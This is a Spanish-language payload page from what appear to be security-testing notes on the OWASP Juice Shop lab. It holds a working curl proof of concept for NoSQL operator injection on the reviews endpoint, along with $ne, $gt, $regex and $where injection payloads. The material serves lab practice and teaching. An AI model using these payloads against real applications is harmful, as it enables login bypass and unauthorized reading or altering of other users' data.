# Payloads — nosql-injection

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/10-nosqli-reviews.md`.
> El resto de payloads de esta página no se ha ejecutado.

## Reseñas: prueba acotada a documentos propios
Crea dos reseñas con la cuenta A, anota sus `_id` y modifícalas con **una** petición.
```bash
BASE=http://localhost:3000
curl -s "$BASE/rest/products/1/reviews" | jq --arg a "$EMAIL_A" '.data[]|select(.author==$a)|._id'
curl -s -X PATCH "$BASE/rest/products/reviews" -H "Authorization: Bearer $TA" \
  -H 'Content-Type: application/json' \
  -d "$(jq -n --arg x "$R1" --arg y "$R2" '{id:{"$in":[$x,$y]},message:"nosqli-poc"}')" | jq .modified
```
**Éxito:** `modified: 2`. El campo aceptó un operador en lugar de un id.

## Operadores (lectura o login en otras apps)
| Objetivo | Payload |
|---|---|
| Distinto de | `{"$ne": null}` |
| Mayor que | `{"$gt": ""}` |
| Prefijo (oráculo) | `{"$regex": "^a"}` |
| Formulario / query | `campo[$ne]=x` |

## `$where` (solo despliegue sin Docker)
| Objetivo | Valor de `:id` |
|---|---|
| Verdadero | `' \|\| true \|\| '` |
| Falso | `' \|\| false \|\| '` |

Codifica en URL. La respuesta puede incluir pedidos ajenos: guarda solo el recuento.

Fuentes: PayloadsAllTheThings (NoSQL Injection), PortSwigger NoSQL injection.
